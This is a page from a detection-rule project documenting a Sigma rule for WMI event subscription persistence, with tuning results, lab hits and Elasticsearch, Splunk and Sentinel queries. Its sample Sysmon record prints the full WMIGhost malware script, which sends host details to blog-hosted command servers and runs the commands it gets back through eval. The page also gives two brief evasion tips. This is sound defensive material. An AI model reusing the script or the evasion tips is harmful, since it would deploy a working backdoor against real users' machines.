<!-- Made by `ruleproof convert` from rules/, cases/, queries/ and results/. Do not edit by hand. -->
[RuleProof](../../README.md) / [All 16 rules](README.md)

# WMI persistence

WMI can run a command whenever something happens, such as five minutes after startup. Attackers use it to come back after a reboot, because it does not show up in the usual startup lists.

| ATT&CK | Severity | First lab | Second lab | Alerts on normal machines |
|---|---|---|---|---|
| [T1546.003](https://attack.mitre.org/techniques/T1546/003/) Windows Management Instrumentation Event Subscription | High | 3 recordings | 2 of 2 | no logs |

## The alert

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="../images/rules/wmi-event-subscription-dark.png">
  <img width="600" src="../images/rules/wmi-event-subscription-light.png" alt="Windows event 20 from PC04.example.corp, with the parts that give the attack away marked in yellow. The same record is below as text.">
</picture>

Sysmon events 20 and 21. Event 20 is the action to run, and event 21 links that action to a trigger.

A script stored inside WMI reads commands from public blog feeds. This is the WMIGhost malware.

<details>
<summary>The same record as text</summary>

```
Channel      Microsoft-Windows-Sysmon/Operational
EventID      20
Computer     PC04.example.corp
RecordID     7195
Time         2019-04-03T18:11:54.1784672Z
Operation    Modified
User         PC04\IEUser
Name         "ProbeScriptFint"
Type         Script
Destination  "var sXmlUrl=\"http://kumardeep.sosblogs.com/The-first-blog-b1/RSS-b1-rss2-posts.htm;http://blogs.rediff.com/anilchopra/feed/;http://www.blogster.com/kapoorsunil09/profile/rss\";var sOwner='XDD';var MAIN=function(){$=this;$.key='W';$.sFeedUrl=sXmlUrl;$.sOwner=sOwner;$.sXmlUrl='';$.oHttp=null;$.oShell=null;$.oStream=null;$.sHostName=null;$.sOSType=null;$.sMacAddress=null;$.sURLParam=null;$.version='2.0.0';$.runtime=5000;$.oWMI=null;$._x=ActiveXObject;};MAIN.prototype={InitObjects:function(){$.oWMI=GetObject('winmgmts:{impersonationLevel=impersonate}!\\\\\\\\.\\\\root\\\\cimv2');$.oShell=new $._x('WScript.Shell');$.oStream=new $._x('ADODB.Stream');$.GetOSInfo();$.GetMacAddress();$.GenerateUrlParam();},WMI:function(sql){return $.oWMI.ExecQuery(sql);},GetOSInfo:function(){var e=new Enumerator($.WMI('Select * from Win32_OperatingSystem'));if(!e.atEnd()){var item=e.item();$.sOSType=item.Caption+item.ServicePackMajorVersion;$.sHostName=item.CSName;}},GetMacAddress:function(){var e=new Enumerator($.WMI('Select * from Win32_NetworkAdapter where PNPDeviceID like \\\"%PCI%\\\" and NetConnectionStatus=2'));if(!e.atEnd()){$.sMacAddress=e.item().MACAddress;}},GenerateUrlParam:function(){var time=new Date();$.sURLParam='cstype=server&authname=servername&authpass=serverpass&hostname='+$.sHostName+'&ostype='+$.sOSType+'&macaddr='+$.sMacAddress+'&owner='+$.sOwner+'&version='+$.version+'&runtime='+$.runtime;$.sURLParam+='&t='+time.getMinutes()+time.getSeconds();},CleanObjects:function(){$.oShell=null;$.oStream=null;var e=new Enumerator($.WMI('Select * from Win32_Process where Name=\\\"scrcons.exe\\\"'));while(!e.atEnd()){e.item().terminate();e.moveNext();}},Decode:function(sourceStr){var keycode=sourceStr.charCodeAt(0);var source=sourceStr.substr(1);var vals=source.split(',');var result='';for(var i=0;i<vals.length;i++){result+=String.fromCharCode(vals[i]^keycode);}return result;},circleDecode:function(sc){var base=sc.charCodeAt(0);var s=base-32;var r='';for(var i=1;i<sc.length;i++){var nc=sc.charCodeAt(i)-s-i+1;if(nc<32){nc=126+(nc-32)%94;}r+=String.fromCharCode(nc);}return r;},MainLoop:function(){$.oHttp=new $._x('Microsoft.XmlHttp');var feedUrlArry=$.sFeedUrl.split(';');var start=new Date();var oXml=new ActiveXObject('MSXML2.DOMDocument.3.0');for(var n=0;n<feedUrlArry.length;n++){var UrlList=new Array();var URLnum=0;try{var tstr=feedUrlArry[n].match('http://.*?\\\\.php');if(tstr!=null){UrlList[URLnum++]=tstr;}else{$.oHttp.Open('GET',feedUrlArry[n],false);$.oHttp.setRequestHeader('User-Agent','Mozilla/5.0 (Windows; U; Windows NT 5.1; rv:1.9.1) Gecko/20090624 Firefox/3.5');$.oHttp.Send();var response=$.oHttp.ResponseText.replace(/(^\\s*)|(\\s*$)/g,'');var re=/<title>@(.*)@<\\/title>+/g;var titleList=response.match(re);for(var i=0;i<titleList.length;i++){try{oXml.loadXML(titleList[i]);var container=oXml.getElementsByTagName('title');var tmpstr=container[0].text.match('@(.*)@');UrlList[URLnum++]=$.circleDecode(tmpstr[1]);}catch(e){}}}for(var Urlindex=0;Urlindex<UrlList.length;Urlindex++){$.sXmlUrl=UrlList[Urlindex];var runnum=360;while(runnum-->0){$.oHttp.Open('POST',$.sXmlUrl,false);$.oHttp.setRequestHeader('CONTENT-TYPE','application/x-www-form-urlencoded');$.oHttp.Send($.sURLParam);var response=$.oHttp.ResponseText.replace(/(^\\s*)|(\\s*$)/g,'');if(response.length>0){var commands=null;var container;try{oXml.loadXML(response);container=oXml.getElementsByTagName('div');for(var i=0;i<container.length;i++){if(container[i].getAttribute('id')=='0a552b5a4352'){commands=eval('('+container[i].text+')').command;}}}catch(e){}if(commands!=null){var commandresult='';for(var i=0;i<commands.length;i++){var result='no response';try{result=eval($.Decode(commands[i].value));}catch(e){}if(i>0){commandresult+=',';}commandresult+='\\''+commands[i].id+'\\':\\''+escape(result)+'\\'';}if(commandresult.length>0){commandresult='{'+commandresult+'}';$.oHttp.Open('POST',$.sXmlUrl,false);$.oHttp.setRequestHeader('CONTENT-TYPE','application/x-www-form-urlencoded');$.oHttp.Send($.sURLParam+'&command=result&commandresult='+commandresult);}}else{$.sXmlUrl='';runnum=0;}}$.runtime=(new Date()).getTime()-start.getTime();WScript.Sleep(10000);}if($.sXmlUrl.length>0){return;}}}catch(e){}}},Fire:function(){$.InitObjects();try{$.MainLoop();}catch(e){}$.CleanObjects();}};new MAIN().Fire();"
```

From `wmighost_sysmon_20_21_1.evtx`.

</details>

## What to do first

1. Read the Destination field. It is the command or script that will run.
2. Compare the name with your hardware and management agents.
3. Check how often it triggers and whether it has run already.
4. Export the filter, consumer and binding before removing all three.

## How an attacker avoids it

- Register the subscription in a namespace Sysmon does not watch.
- Change the program that an existing, trusted subscription runs.

## The rule

```yaml
logsource:
  product: windows
  category: wmi_event
detection:
  selection_binding:
    EventID: 21
  selection_consumer:
    EventID: 20
    Type:
      - 'Command Line'
      - 'Script'
  # Removing a subscription is cleanup, not persistence.
  filter_removed:
    Operation: 'Deleted'
  # Ships with Windows.
  filter_builtin:
    Consumer|contains: 'SCM Event Log Consumer'
  condition: 1 of selection_* and not 1 of filter_*
```

[Open the full rule](../../rules/wmi-event-subscription.yml)

The first draft also alerted when a subscription was deleted, which is cleanup. The final rule ignores deletions and adds event 20, so it sees the command itself and not only the link.

WMIGhost was logged as 'Modified', not 'Created'. If I had written the obvious rule, Operation equals Created, it would have missed real malware.

<details>
<summary>The first draft</summary>

```yaml
logsource:
  product: windows
  category: wmi_event
detection:
  selection:
    EventID: 21
  condition: selection
```

</details>

## Results

| Normal machine | Used for | Events checked | Alerts |
|---|---|---:|---:|
| Windows 10 | tuning | 0 | no logs |
| Server 2022, domain controller | tuning | 0 | no logs |
| Server 2022 | tuning | 0 | no logs |
| Windows 7 | the locked test | 0 | no logs |
| Windows 11 | the locked test | 0 | no logs |
| Windows 11, from 2023 | the locked test | 0 | no logs |
| Server 2022 on Azure | the locked test | 0 | no logs |

Untested, not perfect. None of the seven machines recorded the events this rule reads, so zero alerts here proves nothing.

**Found in the first lab**

- `PanacheSysmon_vs_AtomicRedTeam01.evtx`, records 4056, 4057. Atomic Red Team test.
- `sysmon_20_21_1_CommandLineEventConsumer.evtx`, records 16111, 16112. WinPwnage starting cmd.exe as SYSTEM.
- `wmighost_sysmon_20_21_1.evtx`, records 7195, 7197

**Found in the second lab**

- Empire Elevated WMI Eventing
- Covenant Remote WMI Eventing ActiveScriptEventConsumers

## In your SIEM

<details>
<summary>Elasticsearch, tested on 339,711 events</summary>

```lucene
winlog.channel:Microsoft\-Windows\-Sysmon\/Operational AND ((event.code:(19 OR 20 OR 21)) AND ((event.code:21 OR (event.code:20 AND (winlog.event_data.Type:("Command Line" OR Script)))) AND (NOT (winlog.event_data.Operation:Deleted OR winlog.event_data.Consumer:*SCM\ Event\ Log\ Consumer*))))
```

</details>

<details>
<summary>Splunk, converted but not run</summary>

```spl
source="WinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode IN (19, 20, 21)) (EventCode=21 OR (EventCode=20 (Type IN ("Command Line", "Script")))) NOT (Operation="Deleted" OR Consumer="*SCM Event Log Consumer*")
```

</details>

<details>
<summary>Microsoft Sentinel, converted but not run</summary>

```kusto
Event
| where EventLog in ("Microsoft-Windows-Sysmon/Operational")
| extend Type = extract(@'<Data Name="Type">([^<]*)</Data>', 1, EventData)
| extend Operation = extract(@'<Data Name="Operation">([^<]*)</Data>', 1, EventData)
| extend Consumer = extract(@'<Data Name="Consumer">([^<]*)</Data>', 1, EventData)
| where EventLog =~ "Microsoft-Windows-Sysmon/Operational" and ((EventID in (19, 20, 21)) and ((EventID == 21 or (EventID == 20 and (Type in~ ("Command Line", "Script")))) and (not((Operation =~ "Deleted" or Consumer contains "SCM Event Log Consumer")))))
```

</details>

---

Previous: [Service runs a shell](service-runs-shell.md). Next: [Hidden local account](hidden-local-account.md).
